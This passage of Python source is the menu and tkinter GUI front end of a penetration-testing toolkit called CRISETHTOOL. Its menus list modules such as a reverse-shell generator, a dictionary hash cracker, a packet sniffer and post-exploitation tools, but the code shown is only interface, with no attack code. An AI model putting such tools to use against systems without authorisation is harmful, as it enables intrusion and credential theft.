    '43':('CRYPTO','Base64 Encoder/Decoder'),'44':('CRYPTO','Caesar Cipher'),
    '45':('CRYPTO','Password Strength Analyzer'),
    '46':('UTILS','Generate Reverse Shell'),'47':('UTILS','Generate Wordlist'),
    '48':('UTILS','Log Analyzer'),'49':('UTILS','QR Code Generator'),
    '50':('UTILS','System Information'),
})

SECTION_GRAD.update({
    'RECON': ((0,200,255),(0,80,200)),   'OSINT': ((255,200,0),(255,100,0)),
    'VULN':  ((255,60,60),(180,0,80)),   'NET':   ((0,255,180),(0,160,255)),
    'CRYPTO':((160,0,255),(80,0,200)),   'UTILS': ((200,200,200),(120,120,180)),
    'BLACKHAT': ((255, 0, 0), (128, 0, 0)),
})

ORIG_SECTIONS = [
    {'key':'RECON', 'title':'Reconnaissance (1-10)',         'g':((0,200,255),(0,80,200)),
     'items':[('1','DNS Lookup'),('2','Reverse DNS'),('3','WHOIS Lookup'),('4','Port Scanner'),
              ('5','Subdomain Enumeration'),('6','Email Harvester'),('7','IP Geolocation'),
              ('8','HTTP Headers Analysis'),('9','SSL/TLS Certificate Info'),('10','Traceroute')]},
    {'key':'OSINT', 'title':'OSINT Tools (11-20)',            'g':((255,200,0),(255,100,0)),
     'items':[('11','Username Search'),('12','Email Breach Check'),('13','Phone Lookup'),
              ('14','Social Media Finder'),('15','Domain Reg Info'),('16','IP Address Info'),
              ('17','Metadata Extractor'),('18','Google Dork Gen'),('19','Paste Site Search'),
              ('20','GitHub User Intel')]},
    {'key':'VULN',  'title':'Vulnerability Assessment (21-30)','g':((255,60,60),(180,0,80)),
     'items':[('21','SQL Injection Tester'),('22','XSS Scanner'),('23','Dir Bruteforce'),
              ('24','Weak Password Checker'),('25','SSL/TLS Vuln Check'),
              ('26','Open Port Vulns'),('27','CMS Detection'),('28','Robots.txt Analyzer'),
              ('29','Security Headers Check'),('30','Clickjacking Test')]},
    {'key':'NET',   'title':'Network Tools (31-40)',           'g':((0,255,180),(0,160,255)),
     'items':[('31','Network Scanner'),('32','ARP Spoof Detector'),('33','Packet Sniffer'),
              ('34','Bandwidth Monitor'),('35','MAC Lookup'),('36','Ping Sweep'),
              ('37','DNS Zone Transfer'),('38','WiFi Scanner'),
              ('39','TCP/UDP Test'),('40','Network Interface Info')]},
    {'key':'CRYPTO','title':'Cryptography (41-45)',            'g':((160,0,255),(80,0,200)),
     'items':[('41','Hash Generator (MD5/SHA)'),('42','Hash Cracker (Dict)'),
              ('43','Base64 Encode/Decode'),('44','Caesar Cipher'),
              ('45','Password Strength Analyzer')]},
    {'key':'UTILS', 'title':'Utilities (46-50)',               'g':((200,200,200),(120,120,180)),
     'items':[('46','Generate Reverse Shell'),('47','Generate Wordlist'),
              ('48','Log Analyzer'),('49','QR Code Generator'),('50','System Info')]},
]

ALL_SECTIONS = ORIG_SECTIONS + SECTIONS

def draw_menu():
    w = min(W, 96)
    ts   = datetime.now().strftime('%Y-%m-%d  %H:%M:%S')
    user = os.environ.get('USER', os.environ.get('USERNAME','op'))
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8",80)); my_ip = s.getsockname()[0]; s.close()
    except: my_ip = 'offline'
    sb = f"  \u25c8  CRISETHTOOL v4.0  \u25c8  {len(ALL_FEATURES)} TOOLS  \u25c8  {user}@{platform.node()}  \u00b7  {my_ip}  \u00b7  {ts}  "
    print(_grad_line(sb+' '*max(0,w-len(sb)),(0,180,255),(200,0,255)))
    print()
    MGRADS=[((0,220,255),(100,0,255)),((100,0,255),(255,0,200)),((255,0,200),(255,100,0)),
            ((255,100,0),(0,220,255)),((0,220,255),(0,180,255)),((0,180,255),(200,0,255))]
    for i,line in enumerate(LOGO_LINES):
        print(_grad_line(line,*MGRADS[i%len(MGRADS)]))
    print()
    pw = (w-6)//2
    blank = ' '*(pw+2)
    for i in range(0, len(ALL_SECTIONS), 2):
        lsec = ALL_SECTIONS[i]
        rsec = ALL_SECTIONS[i+1] if i+1<len(ALL_SECTIONS) else None
        ll = _panel(lsec,pw); rl = _panel(rsec,pw) if rsec else []
        for j in range(max(len(ll),len(rl))):
            ls = ll[j] if j<len(ll) else blank
            rs = rl[j] if j<len(rl) else blank
            print(f"  {ls}  {rs}")
        print()
    cb = "  [ 0 ] Exit   [ ? ] Help   [ h ] History   [ 1-50 \u00b7 73-104 ] Run tool  "
    print(_bg(12,12,22)+_rgb(70,70,110)+cb+' '*max(0,w-len(cb))+C.END)
    print()

_history = []

def show_help():
    clr()
    w = min(W,90)
    print(_grad_line('\u2584'*w,(0,200,255),(200,0,255)))
    print(_grad_line("  CRISETHTOOL  \u2500  HELP  ",(0,200,255),(200,0,255)))
    print(_grad_line('\u2580'*w,(0,200,255),(200,0,255))); print()
    rows=[("1-50","Original toolkit \u2014 Recon, OSINT, Vuln, Net, Crypto, Utils"),
          ("73-104","Wave 2 \u2014 API, AD/SMB, Post-Ex, Recon, Encode"),
          ("0","Exit cleanly"),("?","This help"),("h","Session history"),
          ("Ctrl+C","Abort running module"),("",""),
          ("\u26a1","NOBOOT=1 skips the boot animation"),
          ("\u26a1","python3 crisethtool.py 2>&1 | tee run.log")]
    for k,v in rows:
        if not k: print()
        elif k=="\u26a1": print(f"  {_rgb(120,255,0)}\u26a1  {C.END}{_rgb(180,180,180)}{v}{C.END}")
        else: print(f"  {_grad_line(f'{k:<12}',(0,200,255),(200,0,255))}  {_rgb(220,220,220)}{v}{C.END}")
    print()
    input(f"  {_rgb(50,50,70)}[ press Enter to return ]{C.END}  ")
    clr()

def show_history():
    clr()
    w = min(W,90)
    print(_grad_line('\u2584'*w,(200,0,255),(0,200,255)))
    print(_grad_line(f"  SESSION HISTORY  \u2500  {len(_history)} tools run  ",(200,0,255),(0,200,255)))
    print(_grad_line('\u2580'*w,(200,0,255),(0,200,255))); print()
    if not _history:
        print(f"  {_rgb(60,60,80)}No tools run yet.{C.END}\n")
    else:
        for i,(ts,key,sec,nm) in enumerate(_history,1):
            c1,c2=SECTION_GRAD.get(sec,((0,200,255),(200,0,255)))
            print(f"  {_rgb(50,50,70)}{i:>3}.  {ts}{C.END}  {_grad_line(f'[{sec}]',c1,c2)}  {_rgb(210,210,210)}#{key}  {nm}{C.END}")
    print()
    input(f"  {_rgb(50,50,70)}[ press Enter to return ]{C.END}  ")
    clr()

def main():
    if os.environ.get("NOBOOT") != "1":
        boot_sequence()
    clr()
    while True:
        draw_menu()
        try:
            choice = input(_grad_line("  \u276f  ",(0,220,255),(200,0,255))).strip()
        except (KeyboardInterrupt, EOFError):
            clr(); print(f"\n  {_grad_line('  \u25c8  Stay ethical. Goodbye.  \u25c8  ',(0,220,255),(200,0,255))}\n"); sys.exit(0)

        if choice == "0":
            clr(); print(f"\n  {_grad_line('  \u25c8  Stay ethical. Goodbye.  \u25c8  ',(0,220,255),(200,0,255))}\n"); sys.exit(0)
        elif choice in ("?","help"):
            show_help()
        elif choice in ("h","hist","history"):
            show_history()
        elif choice in ALL_FEATURES:
            fn = ALL_FEATURES[choice]
            sec,nm = TOOL_META.get(choice,("TOOL",fn.__name__))
            _history.append((datetime.now().strftime("%H:%M:%S"),choice,sec,nm))
            run_module(choice, fn)
        else:
            clr()
            msg = f"  \u26a1  Tool #{choice} not found (valid: 1-50, 73-104)  " if choice.isdigit() else "  \u26a1  Unknown command \u2014 type ? for help  "
            print(f"\n{_grad_line(msg,(255,120,0),(255,0,80))}\n")
            time.sleep(0.9); clr()






# ══════════════════════════════════════════════════════════════════════════
#  THEME v3  ─  Hackerspace  ·  Matrix Green / Amber / Blood Red
# ══════════════════════════════════════════════════════════════════════════
_BG       = "#030503"   # near-black with faint green tint
_BG2      = "#060a06"   # title / bottom bar
_BG3      = "#0b110b"   # hover / selected highlight
_BG4      = "#020402"   # terminal background — deepest
_SIDEBAR  = "#050805"   # sidebar background
_ACCENT   = "#00ff41"   # primary matrix-green
_ACCENT2  = "#ff8800"   # secondary amber/orange
_ACCENT_D = "#007a20"   # dimmed accent
_GREEN    = "#39ff14"   # neon green (success)
_GREEN_D  = "#1a7a00"
_ORANGE   = "#ff8c00"
_RED      = "#ff2222"
_RED_D    = "#3a0000"   # dark red for abort button bg
_YELLOW   = "#ffc400"
_GHOST    = "#2a4030"
_GHOST2   = "#111a11"
_WHITE    = "#ccffcc"   # green-tinted "white"
_TEXT_DIM = "#3a5040"
_BORDER   = "#0e1a0e"

_SECTION_COLORS = {
    "RECON":     "#00ff41",
    "OSINT":     "#ffc400",
    "VULN":      "#ff2222",
    "NET":       "#39ff14",
    "CRYPTO":    "#ff8800",
    "UTILS":     "#88aa88",
    "API":       "#00ff41",
    "AD/SMB":    "#ff8c00",
    "POST-EX":   "#ff2222",
    "ADV-RECON": "#ff8800",
    "ENCODE":    "#aaff00",
}

_ANSI_COLOR_MAP = {
    "91": _RED,    "92": _GREEN,  "93": _YELLOW, "94": "#44bb44",
    "95": "#ff9933","96": _ACCENT, "97": _WHITE,
    "31": _RED,    "32": _GREEN,  "33": _YELLOW, "34": "#44bb44",
    "35": "#ff9933","36": _ACCENT, "37": _WHITE,
    "1":  _WHITE,
    "38;5;208": _ORANGE,"38;5;135": "#ff9933","38;5;198": "#ff4444",
    "38;5;43":  "#00dd88","38;5;154": "#aaff00","38;5;160": "#cc2200",
    "38;5;240": _GHOST,
}

import re as _re, math as _math
_ANSI_STRIP = _re.compile(r'\x1b\[[0-9;]*[mK]')
_ANSI_RE    = _re.compile(r'(\x1b\[(?P<code>[0-9;]*)m|[^\x1b]+)')

# ══════════════════════════════════════════════════════════════════════════
#  STREAM + INPUT INTERCEPTOR
# ══════════════════════════════════════════════════════════════════════════

class _TermStream:
    def __init__(self, text_widget, q):
        self._w = text_widget
        self._q = q
        self._current_tag = "normal"
        self.encoding = "utf-8"

    def write(self, data):
        if data:
            self._q.put(("write", data))

    def flush(self): pass

    def _parse_and_insert(self, data):
        w = self._w
        for m in _ANSI_RE.finditer(data):
            code = m.group("code")
            text = m.group(0)
            if code is not None:
                if code in ("", "0"):
                    self._current_tag = "normal"
                else:
                    colour = _ANSI_COLOR_MAP.get(code)
                    if colour:
                        tag = f"ansi_{code}"
                        if tag not in w.tag_names():
                            w.tag_configure(tag, foreground=colour)
                        self._current_tag = tag
            else:
                w.insert(tk.END, text, self._current_tag)
        w.see(tk.END)


class _InputInterceptor:
    """Replaces built-in input() with a styled Toplevel dialog."""
    def __init__(self, app):
        self._app = app

    def __call__(self, prompt=""):
        clean = _ANSI_STRIP.sub("", str(prompt)).strip()
        result = queue.Queue()

        def ask():
            d = tk.Toplevel(self._app.root)
            d.title("Input Required")
            d.configure(bg=_BG2)
            d.geometry("500x170")
            d.resizable(False, False)
            d.transient(self._app.root)
            d.grab_set()
            # Centre on parent
            d.update_idletasks()
            px = self._app.root.winfo_x() + self._app.root.winfo_width()//2 - 250
            py = self._app.root.winfo_y() + self._app.root.winfo_height()//2 - 85
            d.geometry(f"+{px}+{py}")

            # Top accent stripe
            tk.Frame(d, bg=_ACCENT, height=2).pack(fill=tk.X)

            header = tk.Frame(d, bg=_BG2)
            header.pack(fill=tk.X, pady=(8,0), padx=14)
            tk.Label(header, text="[?]", font=("Courier New", 14), fg=_ACCENT, bg=_BG2
                     ).pack(side=tk.LEFT, padx=(0,8))
            tk.Label(header, text="INPUT REQUIRED",
                     font=("Courier New", 11, "bold"), fg=_ACCENT, bg=_BG2
                     ).pack(side=tk.LEFT)

            tk.Label(d, text=f"  {clean or 'Enter value:'}",
                     font=("Courier New", 9), fg=_WHITE, bg=_BG2,
                     wraplength=470, justify="left"
                     ).pack(anchor="w", padx=14, pady=(4,0))

            ent_frame = tk.Frame(d, bg=_GHOST2, bd=0)
            ent_frame.pack(fill=tk.X, padx=14, pady=8)
            tk.Frame(ent_frame, bg=_ACCENT, height=1).pack(fill=tk.X)
            var = tk.StringVar()
            ent = tk.Entry(ent_frame, textvariable=var,
                           bg=_BG3, fg=_WHITE, insertbackground=_ACCENT,
                           relief=tk.FLAT, font=("Courier New", 11), bd=0,
                           highlightthickness=0)
            ent.pack(fill=tk.X, ipady=8, padx=6)
            ent.focus_set()

            btn_row = tk.Frame(d, bg=_BG2)
            btn_row.pack(fill=tk.X, padx=14, pady=(0,12))

            def _ok(evt=None):
                result.put(var.get())
                d.destroy()

            def _cancel(evt=None):
                result.put("")
                d.destroy()

            tk.Button(btn_row, text="[>] CONFIRM", command=_ok,
                      bg=_ACCENT, fg=_BG, font=("Courier New", 9, "bold"),
                      relief=tk.FLAT, padx=16, pady=2, cursor="hand2",
                      activebackground="#00bb33", activeforeground=_BG
                      ).pack(side=tk.LEFT)
            tk.Button(btn_row, text="[x] CANCEL", command=_cancel,
                      bg=_GHOST2, fg=_GHOST, font=("Courier New", 9),
                      relief=tk.FLAT, padx=16, pady=2, cursor="hand2"
                      ).pack(side=tk.LEFT, padx=(8,0))

            ent.bind("<Return>", _ok)
            ent.bind("<Escape>", _cancel)
            d.protocol("WM_DELETE_WINDOW", _cancel)
            d.wait_window()

        self._app.root.after(0, ask)
        val = result.get()
        self._app.output_q.put(("write", f"  {clean} {val}\n"))
        return val


# ══════════════════════════════════════════════════════════════════════════
#  MAIN APPLICATION  v2
# ══════════════════════════════════════════════════════════════════════════

class CrisethApp:

    def __init__(self):
        try:
            self.root = tk.Tk()
            self.root.title("[ CRISETHTOOL v4.0 ]  ::  Ethical Hacking Toolkit")
            self.root.geometry("1400x900")
            self.root.minsize(1100, 720)
            self.root.configure(bg=_BG)
            self.root.resizable(True, True)

            # ── state ──
            self.output_q          = queue.Queue()
            self._running_thread   = None
            self._stream           = None
            self._selected_key     = None
            self._orig_input       = builtins.input
            self._run_history      = []   # list of (ts, key, sec, name)
            self._pulse_phase      = 0
            self._status_dot_on    = True
            self._active_tab       = "terminal"

            self._build_ui()
            self._redirect_io()
            self._poll_output()
            self._print_welcome()
            self._pulse_run_btn()
            self._animate_status_dot()
            self._bind_shortcuts()
        except Exception as e:
            import traceback
            traceback.print_exc()
            print(f"CrisethApp.__init__ failed: {e}")
            try:
                input("Press Enter to exit (after fixing error)...")
            except Exception:
                pass
            raise

    # ══════════════════════════════════════════════════════════════════════
    #  UI CONSTRUCTION
    # ══════════════════════════════════════════════════════════════════════

    def _build_ui(self):
        # col 0 = tool panel (fixed), col 1 = terminal (expands)
        self.root.columnconfigure(0, weight=0)
        self.root.columnconfigure(1, weight=1)
        self.root.rowconfigure(0, weight=0)   # titlebar
        self.root.rowconfigure(1, weight=1)   # body

        self._build_titlebar()
        self._build_tool_panel()
        self._build_terminal_panel()

    # ══════════════════════════════════════════════════════════════════════
    #  TITLE BAR
    # ══════════════════════════════════════════════════════════════════════

    def _build_titlebar(self):
        bar = tk.Frame(self.root, bg=_BG2, height=58)
        bar.grid(row=0, column=0, columnspan=2, sticky="ew")
        bar.grid_propagate(False)

        # Rainbow left stripe
        stripe = tk.Frame(bar, width=4, bg=_BG2)
        stripe.pack(side=tk.LEFT, fill=tk.Y)
        for c in (_ACCENT, _ACCENT2, "#ff4444", _YELLOW, _ACCENT):
            tk.Frame(stripe, bg=c, height=11, width=4).pack(fill=tk.X)

        # Logo
        logo = tk.Frame(bar, bg=_BG2)
        logo.pack(side=tk.LEFT, padx=(14, 0))
        tk.Label(logo, text="[*]", font=("Courier New", 12, "bold"),
                 fg=_ACCENT2, bg=_BG2).pack(side=tk.LEFT)
        tk.Label(logo, text=" CRISETHTOOL", font=("Courier New", 17, "bold"),
                 fg=_ACCENT, bg=_BG2).pack(side=tk.LEFT)
        tk.Label(logo, text=" v4.0", font=("Courier New", 9),
                 fg=_ACCENT2, bg=_BG2).pack(side=tk.LEFT, pady=(8, 0))

        # Divider
        tk.Frame(bar, bg=_GHOST2, width=1).pack(
            side=tk.LEFT, fill=tk.Y, padx=18, pady=10)

        # Subtitle
        sub = tk.Frame(bar, bg=_BG2)
        sub.pack(side=tk.LEFT)
        tk.Label(sub, text="Ethical Hacking Toolkit",
                 font=("Courier New", 9, "bold"), fg=_WHITE, bg=_BG2
                 ).pack(anchor="w")
        tk.Label(sub, text="For authorized penetration testing only",
                 font=("Courier New", 7), fg=_TEXT_DIM, bg=_BG2
                 ).pack(anchor="w")

        # Right — status + clock
        right = tk.Frame(bar, bg=_BG2)
        right.pack(side=tk.RIGHT, padx=20, fill=tk.Y)

        top_r = tk.Frame(right, bg=_BG2)
        top_r.pack(anchor="e", pady=(10, 0))
        self._dot_lbl = tk.Label(top_r, text="◉",
                                 font=("Courier New", 11), fg=_GREEN, bg=_BG2)
        self._dot_lbl.pack(side=tk.LEFT, padx=(0, 5))
        self._status_lbl = tk.Label(top_r, text="READY",
                                    font=("Courier New", 10, "bold"),
                                    fg=_GREEN, bg=_BG2)
        self._status_lbl.pack(side=tk.LEFT)

        bot_r = tk.Frame(right, bg=_BG2)
        bot_r.pack(anchor="e")
        self._clock_lbl = tk.Label(bot_r, text="",
                                   font=("Courier New", 8, "bold"),
                                   fg=_WHITE, bg=_BG2)
        self._clock_lbl.pack(anchor="e")
        tk.Label(bot_r, text=f"{len(ALL_FEATURES)} tools loaded",
                 font=("Courier New", 7), fg=_TEXT_DIM, bg=_BG2
                 ).pack(anchor="e")
        self._tick_clock()

        tk.Frame(bar, bg=_GHOST2, height=1).place(
            relx=0, rely=1.0, anchor="sw", relwidth=1)

    # ══════════════════════════════════════════════════════════════════════
    #  LEFT TOOL PANEL  — always-visible section cards
    # ══════════════════════════════════════════════════════════════════════

    def _build_tool_panel(self):
        # Outer container — fixed 340px
        outer = tk.Frame(self.root, bg=_BG2, width=340)
        outer.grid(row=1, column=0, sticky="nsew")
        outer.grid_propagate(False)

        # Right border
        tk.Frame(outer, bg=_GHOST2, width=1).pack(side=tk.RIGHT, fill=tk.Y)

        # Search bar
        search_bg = tk.Frame(outer, bg=_BG3, height=36)
        search_bg.pack(fill=tk.X)
        search_bg.pack_propagate(False)
        tk.Frame(search_bg, bg=_ACCENT, height=1).pack(fill=tk.X, side=tk.BOTTOM)

        sf = tk.Frame(search_bg, bg=_BG3)
        sf.pack(fill=tk.BOTH, expand=True, padx=8, pady=4)
        tk.Label(sf, text="⌕", font=("Courier New", 12),
                 fg=_ACCENT, bg=_BG3).pack(side=tk.LEFT, padx=(2, 4))
        self._search_var = tk.StringVar()
        self._search_var.trace("w", lambda *_: self._filter_tools())
        self._search_entry = tk.Entry(
            sf, textvariable=self._search_var,
            bg=_BG3, fg=_WHITE, insertbackground=_ACCENT,
            relief=tk.FLAT, font=("Courier New", 9), bd=0,
            highlightthickness=0)
        self._search_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, ipady=2)
        tk.Label(sf, text="✕", font=("Courier New", 9),
                 fg=_GHOST, bg=_BG3, cursor="hand2"
                 ).pack(side=tk.LEFT, padx=2
                 )
        sf.winfo_children()[-1].bind(
            "<Button-1>", lambda e: self._search_var.set(""))

        # Scrollable section cards
        canvas = tk.Canvas(outer, bg=_BG2, highlightthickness=0)
        vsb = ttk.Scrollbar(outer, orient="vertical", command=canvas.yview)
        self._tool_frame = tk.Frame(canvas, bg=_BG2)
        self._tool_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all")))
        canvas.create_window((0, 0), window=self._tool_frame, anchor="nw")
        canvas.configure(yscrollcommand=vsb.set)
        vsb.pack(side=tk.RIGHT, fill=tk.Y)
        canvas.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        # Mousewheel
        def _mw(e): canvas.yview_scroll(int(-1 * (e.delta / 120)), "units")
        for w in (canvas, self._tool_frame, outer):
            w.bind("<MouseWheel>", _mw)
            w.bind("<Button-4>", lambda e: canvas.yview_scroll(-1, "units"))
            w.bind("<Button-5>", lambda e: canvas.yview_scroll(1, "units"))

        self._selected_frame   = None
        self._selected_lbl_w   = None
        self._all_tool_widgets = []
        self._build_tool_list()

    def _build_tool_list(self):
        for w in self._tool_frame.winfo_children():
            w.destroy()
        self._all_tool_widgets.clear()
        ft = self._search_var.get().lower().strip()

        for sec in ALL_SECTIONS:
            sk    = sec["key"]
            items = sec["items"]
            col   = _SECTION_COLORS.get(sk, _ACCENT)
            filt  = [(k, nm) for k, nm in items
                     if not ft or ft in nm.lower() or ft in k]
            if not filt:
                continue

            # ── Section card ──────────────────────────────────
            card = tk.Frame(self._tool_frame, bg=_BG2)
            card.pack(fill=tk.X, pady=(8, 0), padx=6)

            # Coloured top bar
            tk.Frame(card, bg=col, height=2).pack(fill=tk.X)

            # Header row
            hdr = tk.Frame(card, bg=_BG3)
            hdr.pack(fill=tk.X)
            tk.Frame(hdr, bg=col, width=3).pack(side=tk.LEFT, fill=tk.Y)
            tk.Label(hdr, text=f" {sk}",
                     font=("Courier New", 9, "bold"),
                     fg=col, bg=_BG3, padx=6, pady=5
                     ).pack(side=tk.LEFT)
            tk.Label(hdr, text=f"{len(filt)}",
                     font=("Courier New", 7, "bold"),
                     fg=_BG, bg=col, padx=5, pady=2
                     ).pack(side=tk.RIGHT, padx=6, pady=4)

            # Tool rows inside card
            body = tk.Frame(card, bg=_BG2)
            body.pack(fill=tk.X)

            for i, (k, nm) in enumerate(filt):
                row_bg = _BG3 if i % 2 == 0 else _BG2
                row = tk.Frame(body, bg=row_bg, cursor="hand2")
                row.pack(fill=tk.X)

                num = tk.Label(row, text=f"{k:>3}",
                               font=("Courier New", 8, "bold"),
                               fg=col, bg=_GHOST2,
                               padx=6, pady=4, width=4)
                num.pack(side=tk.LEFT)

                lbl = tk.Label(row, text=f"  {nm}",
                               font=("Courier New", 9),
                               fg=_TEXT_DIM, bg=row_bg,
                               anchor="w", padx=4, pady=4)
                lbl.pack(side=tk.LEFT, fill=tk.X, expand=True)

                def _sel(e, key=k, name=nm, r=row, l=lbl):
                    self._select_tool(key, name, r, l)
                def _enter(e, r=row, l=lbl):
                    if r is not self._selected_frame:
                        r.configure(bg=_BG3)
                        l.configure(bg=_BG3, fg=_WHITE)
                def _leave(e, r=row, l=lbl, rb=row_bg):
                    if r is not self._selected_frame:
                        r.configure(bg=rb)
                        l.configure(bg=rb, fg=_TEXT_DIM)

                for w in (row, num, lbl):
                    w.bind("<Button-1>", _sel)
                    w.bind("<Enter>",    _enter)
                    w.bind("<Leave>",    _leave)

                self._all_tool_widgets.append((row, lbl, sk, k, nm))

            # Bottom border on card
            tk.Frame(card, bg=_GHOST2, height=1).pack(fill=tk.X)

        # Spacer at bottom
        tk.Frame(self._tool_frame, bg=_BG2, height=12).pack()

    def _filter_tools(self):
        self._build_tool_list()

    def _select_tool(self, key, name, frame, lbl):
        if self._selected_frame:
            try:
                self._selected_frame.configure(bg=_BG3)
                self._selected_lbl_w.configure(bg=_BG3, fg=_TEXT_DIM)
            except Exception:
                pass

        self._selected_key   = key
        self._selected_frame = frame
        self._selected_lbl_w = lbl
        col = _SECTION_COLORS.get(TOOL_META.get(key, ("",))[0], _ACCENT)
        frame.configure(bg=col)
        lbl.configure(bg=col, fg=_BG)

        sec, nm = TOOL_META.get(key, ("TOOL", name))
        self._info_lbl.configure(
            text=f"  [{sec}]  #{key}  ─  {nm}    ·    AUTHORIZED TESTING ONLY",
            fg=col)
        self._sel_lbl.configure(text=f"#{key}  {nm[:52]}", fg=_WHITE)

    # ══════════════════════════════════════════════════════════════════════
    #  RIGHT TERMINAL PANEL
    # ══════════════════════════════════════════════════════════════════════

    def _build_terminal_panel(self):
        right = tk.Frame(self.root, bg=_BG)
        right.grid(row=1, column=1, sticky="nsew")
        right.rowconfigure(2, weight=1)
        right.columnconfigure(0, weight=1)
        self._right = right

        # ── Breadcrumb strip ──
        info_strip = tk.Frame(right, bg=_BG2, height=30)
        info_strip.grid(row=0, column=0, sticky="ew")
        info_strip.grid_propagate(False)
        tk.Frame(info_strip, bg=_ACCENT, width=3).pack(side=tk.LEFT, fill=tk.Y)
        self._info_lbl = tk.Label(
            info_strip,
            text="  Select a tool from the left panel  ·  AUTHORIZED TESTING ONLY",
            font=("Courier New", 8), fg=_GHOST, bg=_BG2, padx=10)
        self._info_lbl.pack(side=tk.LEFT, fill=tk.Y)

        # Run / Abort / Clear buttons right-aligned in the strip
        for txt, cmd, fg, bg in [
            (" [>] RUN ",   self._run_selected, _BG,   _ACCENT),
            (" [x] ABORT ", self._abort_tool,   _RED,  _RED_D),
            (" [~] CLEAR ", self._clear_term,   _GHOST, _GHOST2),
        ]:
            btn = tk.Label(info_strip, text=txt,
                           font=("Courier New", 8, "bold"),
                           fg=fg, bg=bg, padx=4, cursor="hand2")
            btn.pack(side=tk.RIGHT, fill=tk.Y, padx=(0, 1))
            btn.bind("<Button-1>", lambda e, c=cmd: c())
            if txt.startswith(" [>]"):
                self._run_btn = btn

        # ── Tab bar ──
        tab_bar = tk.Frame(right, bg=_BG2, height=28)
        tab_bar.grid(row=1, column=0, sticky="ew")
        tab_bar.grid_propagate(False)
        tk.Frame(tab_bar, bg=_GHOST2, height=1).pack(fill=tk.X, side=tk.TOP)

        self._tab_btns = {}
        for tab_key, tab_label in [("terminal", "▸ TERMINAL"), ("history", "◷ HISTORY")]:
            btn = tk.Label(tab_bar, text=f"  {tab_label}  ",
                           font=("Courier New", 8, "bold"), bg=_BG2,
                           cursor="hand2", padx=6, pady=4)
            btn.pack(side=tk.LEFT)
            btn.bind("<Button-1>", lambda e, k=tab_key: self._show_tab(k))
            self._tab_btns[tab_key] = btn
        self._update_tab_style()

        # ── Tab panels ──
        panels = tk.Frame(right, bg=_BG4)
        panels.grid(row=2, column=0, sticky="nsew")
        panels.rowconfigure(0, weight=1)
        panels.columnconfigure(0, weight=1)

        # Terminal
        self._term_panel = tk.Frame(panels, bg=_BG4)
        self._term_panel.grid(row=0, column=0, sticky="nsew")
        self._term_panel.rowconfigure(0, weight=1)
        self._term_panel.columnconfigure(0, weight=1)

        self.term = scrolledtext.ScrolledText(
            self._term_panel, bg=_BG4, fg=_WHITE,
            font=("Courier New", 10),
            insertbackground=_ACCENT, relief=tk.FLAT,
            wrap=tk.WORD, state=tk.NORMAL, bd=0,
            highlightthickness=1,
            highlightcolor=_ACCENT, highlightbackground=_GHOST2,
            padx=14, pady=10, cursor="arrow")
        self.term.grid(row=0, column=0, sticky="nsew")
        self._configure_term_tags()
        self.term.configure(state=tk.DISABLED)

        self._ctx_menu = tk.Menu(
            self.root, tearoff=0, bg=_BG3, fg=_WHITE,
            activebackground=_BG2, activeforeground=_ACCENT,
            font=("Courier New", 9), bd=0, relief=tk.FLAT)
        self._ctx_menu.add_command(label="  Copy",       command=self._term_copy)
        self._ctx_menu.add_command(label="  Select All", command=self._term_select_all)
        self._ctx_menu.add_separator()
        self._ctx_menu.add_command(label="  Clear",      command=self._clear_term)
        self.term.bind("<Button-3>", self._show_ctx_menu)
        self.term.bind("<Button-2>", self._show_ctx_menu)

        # History
        self._hist_panel = tk.Frame(panels, bg=_BG4)
        self._hist_panel.rowconfigure(0, weight=1)
        self._hist_panel.columnconfigure(0, weight=1)
        self._hist_text = scrolledtext.ScrolledText(
            self._hist_panel, bg=_BG4, fg=_WHITE,
            font=("Courier New", 10), relief=tk.FLAT,
            wrap=tk.WORD, state=tk.DISABLED, bd=0,
            highlightthickness=0, padx=14, pady=12, cursor="arrow")
        self._hist_text.grid(row=0, column=0, sticky="nsew")
        self._hist_text.tag_configure("hdr",   foreground=_ACCENT,  font=("Courier New", 11, "bold"))
        self._hist_text.tag_configure("dim",   foreground=_GHOST)
        self._hist_text.tag_configure("name",  foreground=_WHITE)
        self._hist_text.tag_configure("sec",   foreground=_YELLOW)
        self._hist_text.tag_configure("index", foreground=_ACCENT2)
        self._hist_text.tag_configure("empty", foreground=_TEXT_DIM)

        self._show_tab("terminal")

        # ── Status bar ──
        self._build_status_bar(right)

    def _build_status_bar(self, parent):
        bar = tk.Frame(parent, bg=_BG2, height=28)
        bar.grid(row=3, column=0, sticky="ew")
        bar.grid_propagate(False)
        bar.columnconfigure(2, weight=1)
        tk.Frame(bar, bg=_GHOST2, height=1).grid(
            row=0, column=0, columnspan=4, sticky="ew")

        tk.Frame(bar, bg=_ACCENT, width=3).grid(row=1, column=0, sticky="ns")

        self._sel_lbl = tk.Label(bar, text="  No tool selected",
            font=("Courier New", 8), fg=_GHOST, bg=_BG2)
        self._sel_lbl.grid(row=1, column=1, sticky="w", padx=(8, 0))

        tk.Label(bar,
                 text="Ctrl+R  Run  ·  Ctrl+L  Clear  ·  Esc  Abort",
                 font=("Courier New", 7), fg=_TEXT_DIM, bg=_BG2
                 ).grid(row=1, column=2, sticky="e", padx=16)

    def _configure_term_tags(self):
        t = self.term
        t.tag_configure("normal",  foreground=_WHITE)
        t.tag_configure("section", foreground=_ACCENT, font=("Courier New", 10, "bold"))
        t.tag_configure("success", foreground=_GREEN)
        t.tag_configure("warning", foreground=_YELLOW)
        t.tag_configure("error",   foreground=_RED)
        t.tag_configure("dim",     foreground=_GHOST)
        t.tag_configure("accent2", foreground=_ACCENT2)

    # ══════════════════════════════════════════════════════════════════════
    #  TAB SYSTEM
    # ══════════════════════════════════════════════════════════════════════

    def _show_tab(self, name):
        self._active_tab = name
        if name == "terminal":
            self._term_panel.grid(row=0, column=0, sticky="nsew")
            self._hist_panel.grid_remove()
        else:
            self._hist_panel.grid(row=0, column=0, sticky="nsew")
            self._term_panel.grid_remove()
            self._refresh_history()
        self._update_tab_style()

    def _update_tab_style(self):
        for name, btn in self._tab_btns.items():
            if name == self._active_tab:
                btn.configure(fg=_ACCENT, bg=_BG3,
                              font=("Courier New", 9, "bold"))
            else:
                btn.configure(fg=_GHOST, bg=_BG2,
                              font=("Courier New", 9))

    def _refresh_history(self):
        t = self._hist_text
        t.configure(state=tk.NORMAL)
        t.delete("1.0", tk.END)
